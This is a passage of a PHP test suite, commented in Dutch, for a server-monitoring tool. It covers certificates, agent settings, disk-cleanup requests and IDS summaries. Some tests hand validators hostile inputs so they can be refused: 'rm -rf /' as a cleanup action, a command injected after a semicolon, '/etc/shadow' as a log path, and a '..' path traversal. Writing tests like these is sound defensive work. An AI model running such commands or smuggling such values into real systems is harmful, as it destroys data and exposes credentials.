ok($pqA['state'] === 'pq' && $pqA['fallback'] && $pqA['port'] === 8443 && in_array($pqB['state'], ['pq', 'classic', 'unknown'], true) && $pqB['at'] >= time() - 5
    && isset(Certs::overview()['pq']['state']), 'post-quantum: de test van vandaag wordt bewaard, een oude opnieuw gedaan; het overzicht van Certificaten toont het');

// 1.389.1: de https-poort van de container zelf kiezen (9443 kan al bezet zijn, bv. door Axigen)
$tpBusy = stream_socket_server('tcp://127.0.0.1:0', $tpEn, $tpEs);
$tpB = (int) substr((string) strrchr((string) stream_socket_get_name($tpBusy, false), ':'), 1);
$tpFreeS = stream_socket_server('tcp://127.0.0.1:0', $tpEn, $tpEs);
$tpF = (int) substr((string) strrchr((string) stream_socket_get_name($tpFreeS, false), ':'), 1);
fclose($tpFreeS);
$tpOld = setting('le_tls_port', '');
$tpNoContainer = LetsEncrypt::setTlsPort($tpF, 'ci');
putenv('RZMON_CONTAINER=1');
if (!is_file(LetsEncrypt::NGINX_LE)) {
    $tpLow = LetsEncrypt::setTlsPort(443, 'ci');
    $tpDoor = LetsEncrypt::setTlsPort(OwnCert::port(), 'ci');
    $tpTaken = LetsEncrypt::setTlsPort($tpB, 'ci');
    $tpOk = LetsEncrypt::setTlsPort($tpF, 'ci');
    $tpNow = LetsEncrypt::tlsPort();
    $tpBack = LetsEncrypt::setTlsPort(0, 'ci');
    ok(!LetsEncrypt::portFree($tpB) && !$tpLow['ok'] && !$tpDoor['ok'] && !$tpTaken['ok'] && str_contains((string) $tpTaken['error'], (string) $tpB)
        && $tpOk['ok'] && $tpNow === $tpF && $tpBack['ok'] && LetsEncrypt::tlsPort() === LetsEncrypt::envTlsPort(),
        'https-poort container: bezette poort, poort onder 1024 en de nooddeur geweigerd; een vrije poort wordt gebruikt; leeg = standaard');
}
putenv('RZMON_CONTAINER');
fclose($tpBusy);
save_setting('le_tls_port', $tpOld);
ok(!$tpNoContainer['ok'] && LetsEncrypt::tlsPort() === 443, 'https-poort kiezen kan alleen in de container (gewone installatie: 443)');

// Waarschuwen voordat het verloopt
q("INSERT INTO certs (label, sha256, state, not_after, created_at) VALUES ('bijna weg', ?, 'ready', ?, ?)", [str_repeat('a', 64), date('Y-m-d H:i:s', time() + 10 * 86400), now()]);
$ctW = (int) db()->lastInsertId();
save_setting('certs_warn_day', '');
Certs::cron();
ok((int) q('SELECT warned FROM certs WHERE id = ?', [$ctW])->fetchColumn() === 14, 'verloopt over 10 dagen: een waarschuwing (stap 14 dagen)');
save_setting('certs_warn_day', '');
Certs::cron();
ok((int) q('SELECT warned FROM certs WHERE id = ?', [$ctW])->fetchColumn() === 14 && (string) Certs::cron() === '', 'niet nog eens voor dezelfde stap, en één keer per dag');
q('DELETE FROM certs');
unset($GLOBALS['sm_config']['certs_dir']);
@rmdir($ctDir);
foreach ($ctOld as $ctK => $ctV) {
    if ($ctV === '') {
        q('DELETE FROM settings WHERE name = ?', [$ctK]);
    } else {
        save_setting($ctK, $ctV);
    }
}
unset($GLOBALS['rz_settings']);

section("Let's Encrypt via een CNAME of met de hand (1.390.0)");
ok(LetsEncrypt::shortName('_acme-challenge.reserve.voorbeeld.nl') === '_acme-challenge.reserve' && LetsEncrypt::shortName('_acme-challenge.voorbeeld.nl') === '_acme-challenge',
    'de naam zoals je hem bij je DNS-beheer invult (zonder het domein erachter)');
ok(in_array('acmedns', LetsEncrypt::METHODS, true) && in_array('manual', LetsEncrypt::METHODS, true), 'de manieren CNAME (acme-dns) en met de hand bestaan');
ok(SettingsMeta::isSecret('le_acmedns_secret') && !SettingsMeta::isSecret('le_acmedns'), 'het wachtwoord bij acme-dns is een geheim; de naam voor de CNAME niet');
$leOldA = setting('le_acmedns', '');
$leOldS = setting('le_acmedns_secret', '');
save_setting('le_acmedns', (string) json_encode(['server' => 'https://auth.acme-dns.io', 'fulldomain' => 'abc123.auth.acme-dns.io', 'at' => time()]));
save_setting('le_acmedns_secret', (string) json_encode(['username' => 'u', 'password' => 'geheim-wachtwoord', 'subdomain' => 'abc123']));
ok(LetsEncrypt::acmeDnsPublic() === ['server' => 'https://auth.acme-dns.io', 'fulldomain' => 'abc123.auth.acme-dns.io', 'at' => LetsEncrypt::acmeDnsPublic()['at']]
    && !str_contains((string) json_encode(LetsEncrypt::info()), 'geheim-wachtwoord'), 'de aanmelding bij acme-dns, zonder het wachtwoord (ook niet op de kaart)');
ok(!LetsEncrypt::acmeDnsUpdate('te-kort'), 'acme-dns: alleen een geldige code van 43 tekens');
ok(!LetsEncrypt::acmeDnsRegister('http://onveilig.voorbeeld.nl', 'test')['ok'], 'acme-dns: alleen een https-adres');
ok(str_contains(LetsEncrypt::explain("Hook '--manual-auth-hook' for x ran with error output", 'rz.nl', 'acmedns')[0], 'acme-dns')
    && str_contains(LetsEncrypt::explain('Incorrect TXT record "x" found', 'rz.nl', 'manual')[0], 'TXT-record'), 'fouten via CNAME en met de hand in gewone taal');
save_setting('le_acmedns', (string) $leOldA);
save_setting('le_acmedns_secret', (string) $leOldS);

section("Let's Encrypt: de hook voor certbot (1.394.2)");
// certbot controleert vooraf of het eerste woord van de hook een programma is, en neemt aanhalingstekens daarbij letterlijk mee
$lhAuth = LetsEncrypt::hook('auth', 'acmedns');
$lhFirst = explode(' ', $lhAuth, 2)[0];
ok(!str_contains($lhFirst, "'") && is_executable($lhFirst), 'hook: het eerste woord is een bestaand programma, zonder aanhalingstekens (' . $lhFirst . ')');
ok(str_contains($lhAuth, '/install/install.php --acme-hook auth acmedns') && str_ends_with(LetsEncrypt::hook('cleanup', 'dns'), '--acme-hook cleanup'), 'hook: de juiste opdracht per manier');
ok(str_contains(LetsEncrypt::explain("Unable to find manual-auth-hook command '/usr/local/bin/php' in the PATH.", 'rz.nl', 'acmedns')[0], 'hook'), 'hook niet gevonden: in gewone taal');

section('Toegestane apparaten ook op de reserve (1.394.0)');
ok(Stealth::parentDomain('rzmon.formulaforce.net') === 'formulaforce.net' && Stealth::parentDomain('rzsense-standby.formulaforce.net') === 'formulaforce.net'
    && Stealth::parentDomain('formulaforce.net') === 'formulaforce.net', 'gedeeld domein: hoofdserver en reserve onder hetzelfde domein');
ok(Stealth::parentDomain('192.168.1.10') === null && Stealth::parentDomain('localhost') === null && Stealth::parentDomain('') === null && Stealth::parentDomain('a b.nl') === null,
    'gedeeld domein: niet voor een IP-adres of een naam zonder punt');
ok(!in_array('trusted_devices', Reserve::LOCAL_TABLES, true) && in_array('passkeys', Reserve::LOCAL_TABLES, true) && in_array('remember_tokens', Reserve::LOCAL_TABLES, true),
    'de lijst toegestane apparaten gaat mee naar de reserve; passkeys en Onthoud mij niet');
$tdOldRole = setting('reserve_role', '');
$tdOldKey = setting('reserve_key', '');
$tdOldOwn = setting('reserve_own_devices', '');
save_setting('reserve_role', '');
ok(Stealth::cookieDomain('rzmon.formulaforce.net') === null, 'zonder reserve: het apparaat-cookie blijft voor alleen dit adres');
save_setting('reserve_role', 'reserve');
save_setting('reserve_key', bin2hex(random_bytes(32)));
ok(Stealth::cookieDomain('rzsense-standby.formulaforce.net') === 'formulaforce.net', 'met een reserve: het apparaat-cookie voor het gedeelde domein');
$tdUser = (int) q('SELECT id FROM users ORDER BY id LIMIT 1')->fetchColumn();
$tdOwn = hash('sha256', 'eigen-apparaat-op-de-reserve');
$tdPrim = hash('sha256', 'apparaat-van-de-hoofdserver');
q('DELETE FROM trusted_devices WHERE key_hash IN (?, ?)', [$tdOwn, $tdPrim]);
q('INSERT INTO trusted_devices (user_id, name, key_hash, created_at, last_seen) VALUES (?, ?, ?, ?, ?)', [$tdUser, 'eigen', $tdOwn, now(), now()]);
save_setting('reserve_own_devices', (string) json_encode([$tdOwn]));
$tdGet = new ReflectionMethod('Reserve', 'ownDevices');
$tdGet->setAccessible(true);
$tdPut = new ReflectionMethod('Reserve', 'restoreOwnDevices');
$tdPut->setAccessible(true);
$tdSaved = $tdGet->invoke(null);
// de kopie van de hoofdserver vervangt de lijst: zijn eigen apparaat erin, dat van de reserve niet
q('DELETE FROM trusted_devices WHERE key_hash = ?', [$tdOwn]);
q('INSERT INTO trusted_devices (user_id, name, key_hash, created_at, last_seen) VALUES (?, ?, ?, ?, ?)', [$tdUser, 'hoofd', $tdPrim, now(), now()]);
$tdPut->invoke(null, $tdSaved);
$tdNow = q('SELECT key_hash FROM trusted_devices WHERE key_hash IN (?, ?)', [$tdOwn, $tdPrim])->fetchAll(PDO::FETCH_COLUMN);
ok(count($tdSaved) === 1 && in_array($tdOwn, $tdNow, true) && in_array($tdPrim, $tdNow, true),
    'op de reserve: na de kopie van de hoofdserver staan beide (dat van de hoofdserver en het eigen apparaat van de reserve)');
$tdPut->invoke(null, $tdSaved);
ok((int) q('SELECT COUNT(*) FROM trusted_devices WHERE key_hash = ?', [$tdOwn])->fetchColumn() === 1, 'op de reserve: het eigen apparaat komt er niet dubbel in');
q('DELETE FROM trusted_devices WHERE key_hash IN (?, ?)', [$tdOwn, $tdPrim]);
save_setting('reserve_role', (string) $tdOldRole);
save_setting('reserve_key', (string) $tdOldKey);
save_setting('reserve_own_devices', (string) $tdOldOwn);

section('Grenzen op de server zichtbaar (1.400.0)');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-off', '10.0.0.88', 'agent')");
$offId = (int) q("SELECT id FROM hosts WHERE name = 'ci-off'")->fetchColumn();
$offIn = ['go' => 1, 'cfg' => ['conf' => '/etc/rzsense/agent.conf', 'perm' => '600', 'off' => ['ids_block', 'heal', 'iets_anders', 'ids_block', 'commands_root']]];
$offSt = db()->prepare('REPLACE INTO agent_data (host_id, metric, value, updated_at) VALUES (?, ?, ?, ?)');
AgentAudit::fromAgent(q('SELECT * FROM hosts WHERE id = ?', [$offId])->fetch(), $offIn, $offSt, now(), null);
ok(AgentAudit::off($offId) === ['ids_block', 'heal', 'commands_root'], 'cfg.off: alleen bekende sleutels, zonder dubbele');
ok(AgentAudit::isOff($offId, 'ids_block') && !AgentAudit::isOff($offId, 'watchdog'), 'isOff: IDS_BLOCK=0 wel, WATCHDOG niet');
$offItems = AgentAudit::items(q('SELECT ' . AgentAudit::HOST_COLS . ' FROM hosts WHERE id = ?', [$offId])->fetch(), AgentAudit::cfg($offId));
$offKeys = array_column($offItems, 'key');
ok(in_array('local', $offKeys, true) && str_contains((string) array_column($offItems, 'detail', 'key')['local'], 'IDS_BLOCK=0'), 'verbindingscontrole: 🔒 Op deze server uit, met IDS_BLOCK=0');
ok(!in_array('integrity', $offKeys, true) && !in_array('backup', $offKeys, true) && in_array('config', $offKeys, true), 'Go-agent: geen scriptcontrole of reservekopie, wel de instellingen');
ok(Heal::hold(['id' => 0, 'host_id' => $offId, 'heal' => 'cmd:herstart', 'mode' => 'agent', 'problem_since' => now(), 'heal_state' => '']) === false, 'HEAL=0: niet wachten op een herstel dat nooit komt');
$offOut = Protect::outcome(['type' => 'edr', 'ip' => '', 'detail' => ''], [['t' => 'local', 'icon' => '🔒', 'ok' => null, 'text' => t('niet gestopt: op deze server uitgezet (IDS_BLOCK=0)')]]);
ok($offOut['k'] === 'notified' && str_contains($offOut['text'], 'IDS_BLOCK=0'), 'IDS: niet "wordt gestopt" maar alleen gemeld, met de reden');
q('DELETE FROM agent_data WHERE host_id = ?', [$offId]);
q('DELETE FROM hosts WHERE id = ?', [$offId]);

section('Instellingen van de agent vanuit RzSense (1.401.0)');
ok(AgentConf::clean('CERTS', ' /etc/ssl/a.pem   example.org:443 ') === '/etc/ssl/a.pem example.org:443', 'CERTS: bestanden en host:poort, spaties opgeruimd');
ok(AgentConf::clean('CERTS', 'example.org:99999') === null && AgentConf::clean('CERT_DIRS', '/opt/../etc') === null, 'ongeldige poort of .. in een pad: geweigerd');
ok(AgentConf::clean('AUTH_LOGS', '/etc/shadow') === null && AgentConf::clean('AUTH_LOGS', '/var/log/secure') === '/var/log/secure', 'AUTH_LOGS alleen onder /var/log');
ok(AgentConf::clean('IDS_BLOCK', '1') === null && AgentConf::clean('LOG_DIRS_MAX', '/') === null && AgentConf::clean('COMMANDS', 'root') === null, 'de grenzen kunnen niet vanuit RzSense');
ok(AgentConf::clean('CERT_INTERVAL', '60') === null && AgentConf::clean('CERT_INTERVAL', '900') === '900', 'CERT_INTERVAL tussen 5 minuten en een dag');
ok(AgentConf::clean('PODMAN_USERS', 'none') === 'none' && AgentConf::clean('PODMAN_USERS', 'root; rm') === null, 'PODMAN_USERS: none, auto of namen');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-conf', '10.0.0.89', 'agent')");
$acId = (int) q("SELECT id FROM hosts WHERE name = 'ci-conf'")->fetchColumn();
ok(is_string(AgentConf::save($acId, ['DOCKER' => 'misschien'])), 'opslaan met een ongeldige waarde: foutmelding');
ok(AgentConf::save($acId, ['DOCKER' => '0', 'CERTS' => '', 'IDS_BLOCK' => '1']) === ['DOCKER' => '0'], 'opslaan: leeg = weg, onbekende sleutels genegeerd');
ok(AgentConf::agentLines($acId, false) === [] && AgentConf::agentLines($acId, true) === ["0\tconf\tDOCKER\t0"], 'alleen in een versleuteld antwoord naar de agent');
ok(str_contains(agent_tests_text($acId, true), "0\tconf\tDOCKER\t0") && !str_contains(agent_tests_text($acId, false), "\tconf\t"), 'in de lijst voor de agent, alleen versleuteld');
$acSt = db()->prepare('REPLACE INTO agent_data (host_id, metric, value, updated_at) VALUES (?, ?, ?, ?)');
AgentAudit::fromAgent(q('SELECT * FROM hosts WHERE id = ?', [$acId])->fetch(), ['go' => 1, 'cfg' => ['conf' => '/etc/rzsense/agent.conf', 'perm' => '600', 'set' => ['DOCKER', 'HEAL', 'x']]], $acSt, now(), null);
ok(AgentConf::view($acId)['local'] === ['DOCKER'], 'wat op de server zelf staat (wint), alleen bekende sleutels');
q('DELETE FROM agent_data WHERE host_id = ?', [$acId]);
q('DELETE FROM hosts WHERE id = ?', [$acId]);

// 1.405.0: de stand per onderdeel op de tegels van het groepsoverzicht
$stOld = [setting('pushover_enabled', '0'), setting('pushover_user', ''), setting('ntfy_enabled', '0'), setting('email_enabled', '0'), setting('ha_webhook_enabled', '0'), setting('webpush_enabled', '0')];
foreach (['ntfy_enabled', 'email_enabled', 'ha_webhook_enabled', 'webpush_enabled'] as $k) {
    save_setting($k, '0');
}
save_setting('pushover_enabled', '1');
save_setting('pushover_user', 'ci-test');
$stT = SetTiles::all();
ok(($stT['channels'] ?? null) === ['t' => '1 kanaal aan', 'on' => true] && isset($stT['backup']['t'], $stT['users']['t'], $stT['update']['t'])
    && !array_filter($stT, static fn($v) => !is_string($v['t']) || $v['t'] === '' || !array_key_exists('on', $v)),
    'tegels: per onderdeel een korte stand (tekst en aan/uit), kanalen geteld');
save_setting('pushover_enabled', '0');
ok((SetTiles::all()['channels']['on'] ?? null) === false, 'tegels: geen kanaal aan = uit');
foreach (['pushover_enabled', 'pushover_user', 'ntfy_enabled', 'email_enabled', 'ha_webhook_enabled', 'webpush_enabled'] as $i => $k) {
    save_setting($k, (string) $stOld[$i]);
}

// 1.411.0: wie of wat veroorzaakt een CPU-, RAM- of diskmelding?
q("INSERT INTO hosts (name, address, mode, agent_seen) VALUES ('ci-cause', '10.0.0.90', 'agent', NOW())");
$caH = (int) q("SELECT id FROM hosts WHERE name = 'ci-cause'")->fetchColumn();
q("INSERT INTO checks (host_id, name, type, target, enabled, warn_threshold, crit_threshold) VALUES (?, 'disk /', 'disk', '/', 1, 85, 95), (?, 'disk data', 'disk', '/data', 1, NULL, 90), (?, 'disk x', 'disk', '/data', 1, 80, 90)", [$caH, $caH, $caH]);
ok(Cause::diskScanLines($caH) === ["0\tdiskscan\t85\t/", "0\tdiskscan\t80\t/data"], 'diskscan: per mount de laagste drempel naar de agent');
ok(str_contains(agent_tests_text($caH), "0\tdiskscan\t80\t/data"), 'diskscan: in de lijst voor de agent');
ok(Cause::redact('mysqldump -uroot -pGeheim123 db --password=abc token=xyz -p 8080') === 'mysqldump -uroot -p*** db --password=*** token=*** -p 8080', 'oorzaak: geheimen in de opdrachtregel weggelakt');
Cause::store($caH, ['top' => [
    ['n' => 'mariadbd', 'k' => 1, 'pid' => 812, 'cpu' => 182.5, 'rss' => 2097152, 'user' => 'mysql', 'unit' => 'mariadb.service', 'ctr' => '', 'args' => '/usr/sbin/mariadbd'],
    ['n' => 'php-fpm8.2', 'k' => 12, 'pid' => 900, 'cpu' => 40, 'rss' => 1048576, 'user' => 'www-data', 'unit' => 'php8.2-fpm.service', 'ctr' => '', 'args' => 'php-fpm: pool www'],
    ['n' => 'node', 'k' => 1, 'pid' => 50, 'cpu' => 0, 'rss' => 300000, 'user' => 'root', 'unit' => '', 'ctr' => 'immich', 'args' => "node /app --password=geheim\x01"],
], 'zfs_arc' => 6 * 1073741824, 'diskscan' => [['mount' => '/data', 'at' => time() - 60, 'secs' => 3, 'partial' => 0, 'used' => 91, 'n' => 1000, 'sum' => 9e10, 'since' => time() - 7200,
    'files' => [[5e9, '/data/var/log/journal/abc/system.journal'], [9e9, '/data/backup/vzdump-qemu-100.vma.zst']],
    'dirs' => [[2e10, '/data/var/lib/docker'], [1e10, '/data/var/log/journal']], 'top' => [[3e10, '/data/var']], 'grow' => [[3e9, '/data/var/log/journal']]]]]);
$caT = AgentData::get($caH, 'top');
ok(count($caT['procs']) === 3 && $caT['arc'] === 6 * 1073741824 && $caT['procs'][2]['args'] === 'node /app --password=***', 'oorzaak: top opgeslagen, opdrachtregel schoon en zonder wachtwoord');
$caHost = q('SELECT * FROM hosts WHERE id = ?', [$caH])->fetch();
[$caS, $caL] = Cause::cpu($caHost, 4);
ok($caS === 'meeste CPU: mariadbd 183%' && str_starts_with($caL[1], '1. mariadbd — 183% · 2 GB · dienst mariadb.service · gebruiker mysql · pid 812')
    && str_contains($caL[2], 'php-fpm8.2 (12×) — 40%') && count(array_filter($caL, static fn($l) => str_starts_with($l, '2.') || str_starts_with($l, '3.'))) === 1
    && str_contains(implode("\n", $caL), 'slow query log'), 'oorzaak CPU: de grootste gebruiker kort, de top (alleen wie CPU gebruikt) en advies');
[$caS, $caL] = Cause::ram($caHost, 16 * 1073741824, 4 * 1073741824, 1 * 1073741824);
ok(str_starts_with($caS, 'meeste geheugen: mariadbd 2 GB (13%)') && str_contains($caS, 'ZFS-cache 6 GB') && str_contains($caL[3], 'container immich')
    && str_contains(implode("\n", $caL), 'zfs_arc_max') && str_contains(implode("\n", $caL), 'swap') && str_contains(implode("\n", $caL), 'innodb_buffer_pool_size'),
    'oorzaak RAM: grootste gebruiker, de ZFS-cache, swap en advies');
[$caS, $caL] = Cause::disk($caHost, '/data');
$caJ = implode("\n", $caL);
ok(str_starts_with($caS, 'groeit het snelst: /data/var/log/journal (+2.8 GB)') && str_contains($caL[1], '1. 8.4 GB /data/backup/vzdump-qemu-100.vma.zst')
    && str_contains($caJ, 'journalctl --vacuum-size') && str_contains($caJ, 'docker system prune') && str_contains($caJ, 'Gegroeid sinds'),
    'oorzaak disk: wat groeit, de grootste bestanden (grootste eerst), mappen en advies');
ok(Cause::disk($caHost, '/') === ['', []], 'oorzaak disk: zonder zoektocht niets');
$caMsg = Cause::add('CPU 97%', Cause::cpu($caHost, 4));
ok(str_starts_with($caMsg, "CPU 97% · meeste CPU: mariadbd 183%\n") && mb_strlen($caMsg) < 1000, 'oorzaak: kort achter de eerste regel, de rest eronder, binnen de lengte van een melding');
q("UPDATE checks SET warn_threshold = 1 WHERE host_id = ? AND name = 'disk x'", [$caH]);
AgentData::put($caH, 'disk:/data', ['total' => 100, 'avail' => 9]);
AgentData::put($caH, 'cpu', ['pct' => 97, 'load' => [3, 2, 1], 'cores' => 4]);
$caRes = Checks::run(['type' => 'disk', 'target' => '/data', 'warn_threshold' => 80, 'crit_threshold' => 90, 'reverse_ok' => 0] + q("SELECT * FROM checks WHERE host_id = ? AND name = 'disk x'", [$caH])->fetch(), $caHost);
ok($caRes['status'] === STATUS_CRIT && str_contains($caRes['message'], 'groeit het snelst') && str_contains($caRes['message'], "\n"), 'diskcheck te vol: oorzaak in het bericht');
$caRes = Checks::run(['type' => 'cpu', 'target' => '', 'warn_threshold' => 99, 'crit_threshold' => null, 'reverse_ok' => 0] + q("SELECT * FROM checks WHERE host_id = ? AND name = 'disk x'", [$caH])->fetch(), $caHost);
ok($caRes['status'] === STATUS_OK && !str_contains($caRes['message'], 'meeste'), 'CPU in orde: geen oorzaak erbij');
q("UPDATE agent_data SET value = JSON_SET(value, '$.at', 1) WHERE host_id = ? AND metric = 'top'", [$caH]);
ok(Cause::cpu($caHost, 4) === ['', []], 'oorzaak: een oude meting telt niet');
// 1.412.0: Nu zoeken, opruimen en de RzSense-server zelf via zijn agent
q("UPDATE agent_data SET value = JSON_SET(value, '$.at', ?) WHERE host_id = ? AND metric = 'dscan:/data'", [time() - 60, $caH]);
$caReq = Cause::requestScan($caH, '/data');
ok(Cause::scanRequested($caH, '/data') === $caReq && in_array("0\tdiskscan\t0\t/data\t$caReq", Cause::diskScanLines($caH), true), 'Nu zoeken: het verzoek gaat mee naar de agent');
q("UPDATE agent_data SET value = JSON_SET(value, '$.at', ?) WHERE host_id = ? AND metric = 'dscan:/data'", [$caReq + 1, $caH]);
ok(Cause::scanRequested($caH, '/data') === 0, 'Nu zoeken: afgehandeld zodra er een nieuwere zoektocht is');
q("UPDATE hosts SET agent_version = '1.129.0', os = 'linux' WHERE id = ?", [$caH]);
ok(is_string(Cause::requestClean($caH, '/data', 'docker', 'ci')), 'opruimen: te oude agent geweigerd');
q("UPDATE hosts SET agent_version = '1.130.0' WHERE id = ?", [$caH]);
ok(is_string(Cause::requestClean($caH, '/data', 'rm -rf /', 'ci')) && is_string(Cause::requestClean($caH, 'data', 'docker', 'ci')), 'opruimen: alleen vaste acties en een echt pad');
$caId = Cause::requestClean($caH, '/data', 'docker', 'ci');
ok(is_int($caId) && Cause::cleanLines($caH, false) === [] && Cause::cleanLines($caH, true) === ["0\tdclean\t$caId\tdocker\t/data"], 'opruimen: verzoek alleen over een versleutelde verbinding');
$caView = Cause::diskView($caHost, '/data');
ok($caView['agent'] && $caView['pending'] !== null && in_array('docker', array_column($caView['clean'], 'key'), true) && in_array('journal', array_column($caView['clean'], 'key'), true), 'opruimen: de popup toont wat past en dat het loopt');
q("UPDATE agent_data SET value = JSON_SET(value, '$.at', ?) WHERE host_id = ? AND metric = 'dscan:/data'", [time() - 60, $caH]);
Cause::cleanResult($caHost, ['dclean' => ['id' => $caId, 'ok' => 1, 'freed' => 2147483648, 'msg' => "Total reclaimed space: 2GB\x07"]]);
$caDone = AgentData::get($caH, 'dclean');
ok(($caDone['ok'] ?? 0) === 1 && ($caDone['freed'] ?? 0) === 2147483648 && !str_contains((string) $caDone['msg'], "\x07") && Cause::cleanLines($caH, true) === []
    && Cause::scanRequested($caH, '/data') > 0 && (int) q("SELECT COUNT(*) FROM host_actions WHERE host_id = ? AND module = 'disk'", [$caH])->fetchColumn() === 2,
    'opruimen: resultaat bewaard, in het actielogboek, en daarna opnieuw zoeken');
Cause::cleanResult($caHost, ['dclean' => ['id' => $caId, 'ok' => 1, 'freed' => 5]]);
ok((int) q("SELECT COUNT(*) FROM host_actions WHERE host_id = ? AND module = 'disk'", [$caH])->fetchColumn() === 2, 'opruimen: hetzelfde resultaat twee keer telt één keer');
if (Cause::ownMid() !== '') {
    AgentData::put($caH, 'mid', Cause::ownMid());
    $caLocal = Cause::agentHostFor(['id' => 999999, 'mode' => 'local']);
    ok(Cause::isOwnMachine($caH) && $caLocal !== null && (int) $caLocal['id'] === $caH, 'lokale checks: de oorzaak via de agent op dezelfde machine');
}
ok(Cause::agentHostFor(['id' => 5, 'mode' => 'remote']) === null, 'zonder agent: geen oorzaak');
Cause::store($caH, ['diskscan' => [['mount' => 'C:', 'at' => time(), 'files' => [[9e9, 'C:/pagefile.sys']], 'dirs' => [[2e10, 'C:/Windows/WinSxS'], [5e9, 'C:/Windows/SoftwareDistribution/Download']], 'top' => [[3e10, 'C:/Windows']]]],
    'top' => [['n' => 'MsMpEng', 'k' => 1, 'pid' => 4321, 'cpu' => 88, 'rss' => 300000, 'unit' => 'WinDefend', 'args' => 'C:/ProgramData/Microsoft/Windows Defender/MsMpEng.exe']]]);
$caW = implode("\n", Cause::disk($caHost, 'C:')[1]);
ok(str_contains($caW, 'WinSxS') && str_contains($caW, 'StartComponentCleanup') && str_contains($caW, 'Windows Update') && str_contains(implode("\n", Cause::cpu($caHost, 4)[1]), 'Defender'),
    'Windows: oorzaak en advies voor schijf C: en voor Defender');
ok(Cause::diskView($caHost, 'C:')['can_clean'] === false, 'Windows: geen opruimknop (alleen advies)');
q('DELETE FROM host_actions WHERE host_id = ?', [$caH]);
q('DELETE FROM agent_data WHERE host_id = ?', [$caH]);
q('DELETE FROM checks WHERE host_id = ?', [$caH]);
q('DELETE FROM hosts WHERE id = ?', [$caH]);

// 1.414.0: wat er doorheen ging (IDS-pagina en ochtendsamenvatting)
section('IDS: doorgelaten');
q("INSERT INTO hosts (name, address, mode, agent_seen) VALUES ('ci-pass', '10.0.0.92', 'agent', NOW())");
$psH = (int) q("SELECT id FROM hosts WHERE name = 'ci-pass'")->fetchColumn();
$psBefore = Protect::passSummary(24);
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, ip) VALUES (?, 1, 'files', 'ps1', 'Bestand gewijzigd', NULL)", [$psH]);
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, ip) VALUES (?, 1, 'logins', 'ps2', 'SSH van buiten', '192.0.2.10')", [$psH]);
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, ip) VALUES (?, 1, 'logins', 'ps3', 'SSH van binnen', '192.168.1.20')", [$psH]);
$ps = Protect::passSummary(24);
ok($ps['n'] - $psBefore['n'] === 3 && $ps['local'] - $psBefore['local'] === 1 && $ps['pass'] - $psBefore['pass'] === 1 && $ps['allowed'] - $psBefore['allowed'] === 1,
    'doorgelaten: alleen gemeld van buiten telt, eigen netwerk en een gebeurtenis op de server apart');
$psSet = setting('ids_enabled', '0');
save_setting('ids_enabled', '1');
ok((bool) array_filter(Brief::facts(), static fn($f) => $f['k'] === 'ids_pass' && str_contains($f['t'], 'doorgelaten')), 'in de ochtendsamenvatting: wat het IDS doorliet');
save_setting('ids_enabled', $psSet);
q('DELETE FROM ids_incidents WHERE host_id = ?', [$psH]);
q('DELETE FROM hosts WHERE id = ?', [$psH]);

// 1.415.0: --web (bereikbaarheid in de terminal)
section('Bereikbaarheid: --web');
$wsKeep = [];
foreach (['reserve_role', 'admin_url', 'reserve_primary_url', 'reserve_primary_admin', 'https_only', 'http_login_block'] as $k) {
    $wsKeep[$k] = setting($k, '');
}
save_setting('reserve_role', 'reserve');
save_setting('admin_url', 'https://localhost:9444');
save_setting('reserve_primary_url', 'https://127.0.0.1');
save_setting('reserve_primary_admin', '');
save_setting('https_only', '1');
$wsR = WebStatus::report();
$wsT = WebStatus::text($wsR);
ok($wsR['redirect'] === 'https://localhost:9444' && $wsR['to_primary'] === true && str_contains($wsT, 'wijst naar de hoofdserver') && str_contains($wsT, '--web adres'),
    'Standby met het beheeradres van de hoofdserver: --web zegt waarom je op de hoofdserver uitkomt');
ok(!WebStatus::setAdmin('http://x')['ok'] && !WebStatus::setAdmin('https://x.nl/pad')['ok'], 'beheeradres: alleen https zonder pad');
ok(WebStatus::setAdmin('leeg')['ok'] && setting('admin_url', 'x') === '' && setting('https_only', 'x') === '0' && WebStatus::report()['redirect'] === '',
    'beheeradres leeg: niet meer doorsturen');
ok(!WebStatus::setPort('9444')['ok'], 'https-poort instellen kan alleen in de container');
// 1.423.0: --web lan-beheerder / lan-zonder-login aan|uit
$wsLan = [setting('lan_no_login', '0'), setting('lan_as_admin', '0'), setting('trusted_networks', '')];
save_setting('lan_no_login', '1');
save_setting('lan_as_admin', '1');
save_setting('trusted_networks', '192.168.1.0/24');
ok(str_contains(WebStatus::text(WebStatus::report()), '--web lan-beheerder uit'), '--web noemt hoe je "als beheerder" uitzet');
ok(WebStatus::setLan('lan-beheerder', 'uit')['ok'] && setting('lan_as_admin', 'x') === '0' && setting('lan_no_login', 'x') === '1'
    && lan_user()['role'] === 'readonly', 'lan-beheerder uit: thuis alleen lezen, zonder inloggen blijft');
ok(!WebStatus::setLan('lan-beheerder', 'misschien')['ok'] && setting('lan_as_admin', 'x') === '0', 'lan-beheerder: alleen aan of uit');
save_setting('trusted_networks', '');
save_setting('lan_no_login', '0');
ok(!WebStatus::setLan('lan-zonder-login', 'aan')['ok'] && setting('lan_no_login', 'x') === '0', 'zonder inloggen aan kan niet zonder lokale netwerken');
save_setting('lan_no_login', $wsLan[0]);
save_setting('lan_as_admin', $wsLan[1]);
save_setting('trusted_networks', $wsLan[2]);
$wsSrv = @stream_socket_server('tcp://127.0.0.1:0');
$wsPort = $wsSrv ? (int) substr((string) stream_socket_get_name($wsSrv, false), strrpos((string) stream_socket_get_name($wsSrv, false), ':') + 1) : 0;
$wsTxt = WebStatus::text(['mode' => 'container', 'web' => ['port' => 8080, 'up' => true], 'door' => ['port' => 8443, 'up' => true],
    'tls' => ['port' => $wsPort, 'up' => WebStatus::listening($wsPort), 'block' => 0, 'from' => 'standaard'], 'cert' => null, 'why' => '', 'role' => '',
    'admin' => '', 'admin_ips' => [], 'https_only' => false, 'login_block' => false, 'foreign' => false, 'primary' => '', 'primary_admin' => '',
    'primary_ips' => [], 'redirect' => '', 'to_primary' => false, 'trusted' => '']);
ok($wsPort > 0 && str_contains($wsTxt, 'bezet door een ander programma'), 'https-poort bezet door een ander programma (bv. Axigen): niet als ✔ tonen');
if ($wsSrv) {
    fclose($wsSrv);
}
foreach ($wsKeep as $k => $v) {
    save_setting($k, (string) $v);
}

// 1.416.0: de toegang van een server blijft bij terugzetten en bij de sync van de Standby
